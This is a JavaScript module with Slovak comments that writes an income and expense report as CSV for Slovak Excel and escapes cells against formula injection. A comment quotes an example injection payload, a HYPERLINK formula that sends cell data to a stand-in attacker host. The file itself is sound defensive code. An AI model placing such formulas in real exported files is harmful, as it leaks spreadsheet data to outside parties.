// Report pre Excel: CSV s ; a desatinnou čiarkou, aby ho slovenský Excel otvoril správne.

/**
 * 🔒 CSV / Formula injection: názvy kategórií pochádzajú zo súboru, ktorý nahral používateľ.
 * Ak by kategória bola napr. =HYPERLINK("https://zly.sk?d="&A1;"Klikni"), Excel by ju po otvorení
 * reportu vykonal ako vzorec. Bunky začínajúce na = + - @ (alebo tab/CR) preto začneme apostrofom,
 * vďaka čomu ich Excel zobrazí ako obyčajný text. (Odporúčanie OWASP.)
 *
 * Zároveň bunku obalíme úvodzovkami, ak obsahuje oddeľovač, úvodzovky alebo nový riadok –
 * inak by "Billa; a.s." rozbila stĺpce.
 */
export function csvCell(value) {
  let text = String(value ?? '');
  const isPlainNumber = /^-?\d+(,\d+)?$/.test(text); // -12,50 je číslo, nie vzorec – necháme ho tak
  if (!isPlainNumber && /^[=+\-@\t\r]/.test(text)) text = `'${text}`;
  if (/[;"\n\r]/.test(text)) text = `"${text.replace(/"/g, '""')}"`;
  return text;
}

const money = (x) => x.toFixed(2).replace('.', ',');

export function* reportCsv(result) {
  const row = (...cells) => cells.map(csvCell).join(';') + '\n';
  yield '﻿'; // BOM → Excel spozná UTF-8 a diakritiku
  yield row('Sekcia', 'Názov', 'Príjmy', 'Výdavky', 'Počet transakcií');
  for (const c of result.categories) yield row('Kategória', c.name, money(c.income), money(c.expense), c.count);
  for (const m of result.months) yield row('Mesiac', m.month, money(m.income), money(m.expense), m.count);
  yield row('Spolu', '', money(result.totals.income), money(result.totals.expense), result.rows);
}
